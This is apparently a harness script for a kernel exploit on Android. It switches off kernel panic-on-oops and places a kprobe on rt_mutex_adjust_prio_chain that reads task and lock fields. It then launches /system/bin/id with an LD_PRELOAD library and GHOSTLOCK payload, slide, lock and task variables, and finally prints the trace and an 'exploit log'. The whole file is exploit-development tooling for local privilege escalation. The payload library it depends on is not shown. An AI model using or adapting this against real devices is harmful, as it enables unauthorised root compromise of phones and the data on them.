#!/system/bin/sh
# usage: tb_walk.sh <ZERO> <LOCK> <SCR> <IDLE>
ZERO=$1; LOCK=$2; SCR=$3; IDLE=$4
T=/sys/kernel/tracing
cd $T || exit 1
echo 0 > /proc/sys/kernel/panic_on_oops 2>/dev/null
echo 0 > /proc/sys/kernel/panic 2>/dev/null
[ -e events/kprobes/enable ] && echo 0 > events/kprobes/enable 2>/dev/null
for d in events/kprobes/*; do [ -d "$d" ] && echo 0 > "$d/enable" 2>/dev/null; done
sleep 0.8
echo > kprobe_events || { echo clear_failed; exit 1; }
P='p:apc rt_mutex_adjust_prio_chain task=%x0 next=%x3 orig=%x2 pbo=+0x8f8(%x0):u64 pc=+0(+0x8f8(%x0)):u64 lk=+0x38(+0x8f8(%x0)):u64 pr=+0x40(+0x8f8(%x0)):u32'
echo "$P" > kprobe_events || { echo add_failed; exit 1; }
cat kprobe_events
echo 1 > events/kprobes/apc/enable
echo 1 > tracing_on
echo > trace
cd /data/local/tmp
env GHOSTLOCK_NOKALLSYMS=1 GHOSTLOCK_SLIDE_ONLY=1 GHOSTLOCK_SLIDE=1000 \
    GHOSTLOCK_PAYLOAD=1 GHOSTLOCK_LOCK=$LOCK GHOSTLOCK_P=$ZERO \
    GHOSTLOCK_C=$SCR GHOSTLOCK_TASK=$IDLE \
    LD_PRELOAD=/data/local/tmp/preload.so timeout -s KILL 6 /system/bin/id \
    </dev/null >/dev/null 2>&1
sleep 0.5
echo 0 > tracing_on 2>/dev/null
sleep 0.3
echo "=== walk trace ==="
tail -12 $T/trace
echo "=== exploit log ==="
tail -4 $(ls -t /sdcard/Download/log_*.txt 2>/dev/null | head -1) 2>/dev/null
